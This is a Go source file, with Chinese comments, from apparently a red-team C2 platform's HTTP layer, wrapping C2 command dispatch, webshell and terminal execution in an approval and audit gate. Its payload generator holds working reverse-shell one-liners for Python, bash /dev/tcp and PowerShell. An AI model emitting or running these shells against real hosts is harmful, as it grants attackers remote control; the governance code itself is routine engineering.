package httpapi

import (
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"net/http"
	"time"

	"linksec/goserver/internal/gov"
	"linksec/goserver/internal/model"
)

// governedExecTimeout 是审批执行的总预算：审批动作同步执行，必须有上界。
// 终端命令自身的超时由 gov.ShellRunner 再收紧一层。
const governedExecTimeout = 60 * time.Second

// execResult 是受治理动作的领域结果：响应状态码 + 响应体。
type execResult struct {
	Status int
	Body   any
}

// execError 是领域执行失败，带 HTTP 状态码。
type execError struct {
	Status  int
	Message string
}

func (e *execError) Error() string { return e.Message }

func notFound(msg string) error {
	return &execError{Status: http.StatusNotFound, Message: msg}
}

// setupGovernance 装配进程内治理模块：动作目录、策略快照、身份解析、
// 审批单接口与执行器注册表。所有受治理路由共用这一份配置。
func (s *Server) setupGovernance() {
	s.gov = gov.New(gov.Config{
		Actions: gov.Catalog,
		Policy:  s.govPolicy,
		Actor:   s.govActor,
		Open:    s.openApproval,
		Audit:   s.Audit,
	})
	s.gov.Register("c2.command", s.execC2Command)
	s.gov.Register("c2.payload", s.execC2Payload)
	s.gov.Register("webshell.exec", s.execWebshellExec)
	s.gov.Register("terminal.exec", func(ctx context.Context, in gov.Input) (any, error) {
		return s.execTerminal(ctx, in, "terminal_exec")
	})
	s.gov.Register("terminal.stream", func(ctx context.Context, in gov.Input) (any, error) {
		return s.execTerminal(ctx, in, "terminal_stream")
	})
	s.gov.Register("skill.exec", s.execSkill)
}

// govPolicy 是裁决所需的环境快照（每次请求取一次，保证同一次裁决一致）。
func (s *Server) govPolicy() gov.Policy {
	st := s.settingsSnapshot()
	return gov.Policy{
		ApprovalMode: boolOf(st["approval_mode"]),
		AdminBypass:  boolOf(st["approval_admin_bypass"]),
		Capabilities: map[string]bool{
			"c2_enabled":       boolOf(st["c2_enabled"]),
			"webshell_enabled": boolOf(st["webshell_enabled"]),
			"terminal_enabled": boolOf(st["terminal_enabled"]),
		},
	}
}

// govActor 解析受治理路由的调用者。登录保护关闭时，治理门按匿名管理员
// 处理（与「关闭登录保护 = 全量开放」的既有语义一致）。
func (s *Server) govActor(r *http.Request) (gov.Actor, bool) {
	if u := s.rbac.Authenticate(r); u != nil {
		return s.actorFor(u), true
	}
	if !s.rbac.AuthEnabled() {
		return gov.Actor{
			Username: "anonymous", Role: "admin",
			Permits: func(string) bool { return true },
		}, true
	}
	return gov.Actor{}, false
}

// actorFor 把已认证用户转换为治理身份。
func (s *Server) actorFor(u *model.User) gov.Actor {
	return gov.Actor{
		Username: u.Username, Role: u.Role,
		Permits: func(permission string) bool { return s.rbac.HasPerm(u, permission) },
	}
}

// openApproval 把待审批动作落成审批单。审批单保存动作 ID、路径参数与
// 解码后的请求体；批准时据此直接调用执行器，不再重放 HTTP 请求。
func (s *Server) openApproval(ar gov.ApprovalRequest) (string, error) {
	aid := genID()
	requester := ar.Actor.Username
	if requester == "" {
		requester = "anonymous"
	}
	s.approvals.put(aid, map[string]any{
		"id": aid, "action_id": ar.Action.ID, "display": ar.Action.Display,
		"method": ar.Method, "path": ar.Path, "query_string": ar.Query,
		"params": ar.Params, "requester": requester, "status": "pending",
		"json_body": ar.Body, "created_at": nowISO(),
		"decided_by": nil, "result": nil,
	})
	s.Persist()
	return aid, nil
}

// governed 返回受治理路由的 HTTP 适配器：从 Gate 放入上下文的输入里
// 取参数 / 请求体 / 身份，交给唯一的执行入口 Governor.Execute。
func (s *Server) governed(actionID string) http.HandlerFunc {
	return func(w http.ResponseWriter, r *http.Request) {
		in, ok := gov.InputFrom(r)
		if !ok {
			writeJSON(w, http.StatusInternalServerError, map[string]any{"error": "治理上下文缺失"})
			return
		}
		out, err := s.gov.Execute(r.Context(), actionID, in)
		if err != nil {
			s.writeExecError(w, err)
			return
		}
		writeExecResult(w, out)
	}
}

// executeApproved 执行一张已批准的审批单，返回 (HTTP 状态码, 结果标签, 领域结果)。
func (s *Server) executeApproved(ctx context.Context, a map[string]any, approver *model.User) (int, string, any) {
	actionID := orStr(a["action_id"], "")
	if actionID == "" {
		return http.StatusBadRequest, "审批单缺少动作标识（旧版本审批单），请重新提交申请", nil
	}
	ctx, cancel := context.WithTimeout(ctx, governedExecTimeout)
	defer cancel()
	out, err := s.gov.ExecuteApproved(ctx, actionID, gov.Input{
		Params: stringMap(a["params"]),
		Body:   bodyMap(a["json_body"]),
		Actor:  s.actorFor(approver),
	})
	if err != nil {
		code := http.StatusInternalServerError
		var ee *execError
		if errors.As(err, &ee) {
			code = ee.Status
		}
		if gov.IsDenied(err) {
			code = http.StatusForbidden
		}
		return code, err.Error(), nil
	}
	if res, ok := out.(execResult); ok {
		return res.Status, "executed", res.Body
	}
	return http.StatusOK, "executed", out
}

// writeExecResult 写受治理动作的成功响应。
func writeExecResult(w http.ResponseWriter, out any) {
	if res, ok := out.(execResult); ok {
		writeJSON(w, res.Status, res.Body)
		return
	}
	writeJSON(w, http.StatusOK, out)
}

// writeExecError 把治理拒绝与领域错误映射为 HTTP 响应。
func (s *Server) writeExecError(w http.ResponseWriter, err error) {
	var denied *gov.ErrDenied
	if errors.As(err, &denied) {
		writeJSON(w, http.StatusForbidden, map[string]any{"error": denied.Error()})
		return
	}
	var pending *gov.ErrApprovalRequired
	if errors.As(err, &pending) {
		writeJSON(w, http.StatusForbidden, map[string]any{"error": pending.Error()})
		return
	}
	var ee *execError
	if errors.As(err, &ee) {
		writeJSON(w, ee.Status, map[string]any{"error": ee.Message})
		return
	}
	writeJSON(w, http.StatusInternalServerError, map[string]any{"error": err.Error()})
}

// ── 受治理动作的领域执行器 ──────────────────────────────────────────

func (s *Server) execC2Command(_ context.Context, in gov.Input) (any, error) {
	sid := in.Params["sid"]
	var rec map[string]any
	if !s.c2.get(sid, &rec) {
		return nil, notFound("会话不存在")
	}
	cmd := map[string]any{
		"id": genID(), "command": orStr(in.Body["command"], ""), "status": "pending",
		"result": "", "created_at": nowISO(),
	}
	cmds, _ := rec["commands"].([]any)
	rec["commands"] = append(cmds, cmd)
	rec["last_seen"] = nowISO()
	s.c2.put(sid, rec)
	s.Audit("c2_command", fmt.Sprintf("C2 指令下发：%v", in.Body["command"]))
	s.Persist()
	return execResult{Status: http.StatusCreated, Body: cmd}, nil
}

func (s *Server) execC2Payload(_ context.Context, in gov.Input) (any, error) {
	ptype := orStr(in.Body["type"], "python")
	lhost := orStr(in.Body["lhost"], "127.0.0.1")
	lport := orStr(in.Body["lport"], "4444")
	payload := map[string]string{
		"python":     fmt.Sprintf("python3 -c 'import socket,subprocess;s=socket.socket();s.connect((\"%s\",%s));[subprocess.Popen(i,shell=True) for i in ([\"/bin/sh\",\"-i\"],)]'"+"'", lhost, lport),
		"bash":       fmt.Sprintf("bash -i >& /dev/tcp/%s/%s 0>&1", lhost, lport),
		"powershell": fmt.Sprintf("powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('%s',%s);$s=$c.GetStream();[byte[]]$b=0..65535|%%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$t=[Text.Encoding]::ASCII.GetBytes($sb2);$s.Write($t,0,$t.Length)}\"", lhost, lport),
	}
	body, ok := payload[ptype]
	if !ok {
		return nil, &execError{Status: http.StatusBadRequest, Message: "未知类型"}
	}
	s.Audit("c2_payload", "Payload 生成："+ptype)
	return execResult{Status: http.StatusOK, Body: map[string]any{"type": ptype, "payload": body}}, nil
}

func (s *Server) execWebshellExec(_ context.Context, in gov.Input) (any, error) {
	wid := in.Params["wid"]
	var rec map[string]any
	if !s.webshells.get(wid, &rec) {
		return nil, notFound("不存在")
	}
	command := orStr(in.Body["command"], "")
	s.Audit("webshell_exec", "WebShell 执行："+command)
	return execResult{Status: http.StatusOK, Body: map[string]any{
		"output":  "（演示环境：命令已记录，真实执行由目标 WebShell 完成）",
		"command": command,
	}}, nil
}

func (s *Server) execTerminal(ctx context.Context, in gov.Input, event string) (any, error) {
	cmd := orStr(in.Body["command"], "")
	out, err := s.runner.Run(ctx, cmd)
	detail := "执行命令：" + cmd
	if err != nil {
		detail += "（" + err.Error() + "）"
	}
	s.Audit(event, detail)
	body := map[string]any{"command": cmd, "output": out}
	if err != nil {
		body["error"] = err.Error()
	}
	return execResult{Status: http.StatusOK, Body: body}, nil
}

func (s *Server) execSkill(_ context.Context, in gov.Input) (any, error) {
	sid := in.Params["sid"]
	var k map[string]any
	if !s.skills.get(sid, &k) {
		return nil, notFound("不存在")
	}
	s.Audit("skill_execute", "执行技能 "+orStr(k["name"], sid))
	return execResult{Status: http.StatusOK, Body: map[string]any{"ok": true, "skill": sid}}, nil
}

// ── 审批单字段解码 ────────────────────────────────────────────────

func stringMap(v any) map[string]string {
	out := map[string]string{}
	m, _ := v.(map[string]any)
	for key, value := range m {
		if s, ok := value.(string); ok {
			out[key] = s
		}
	}
	return out
}

func bodyMap(v any) map[string]any {
	switch body := v.(type) {
	case map[string]any:
		return body
	case json.RawMessage:
		out := map[string]any{}
		if json.Unmarshal(body, &out) == nil {
			return out
		}
	case string:
		out := map[string]any{}
		if json.Unmarshal([]byte(body), &out) == nil {
			return out
		}
	}
	return map[string]any{}
}

// reconcileApprovals 把重启前停在 executing 的审批单标记为失败：
// 进程已中断，无法证明动作执行完成，不能留下永久卡住的审批单。
func (s *Server) reconcileApprovals() {
	changed := false
	for _, raw := range s.approvals.list() {
		var a map[string]any
		if json.Unmarshal(raw, &a) != nil || a["status"] != "executing" {
			continue
		}
		id := orStr(a["id"], "")
		if id == "" {
			continue
		}
		a["status"] = "failed"
		a["result"] = "执行中断（服务重启）"
		a["http_status"] = nil
		s.approvals.put(id, a)
		changed = true
	}
	if changed {
		s.saveUnit("approvals", s.approvals.snapshot())
	}
}
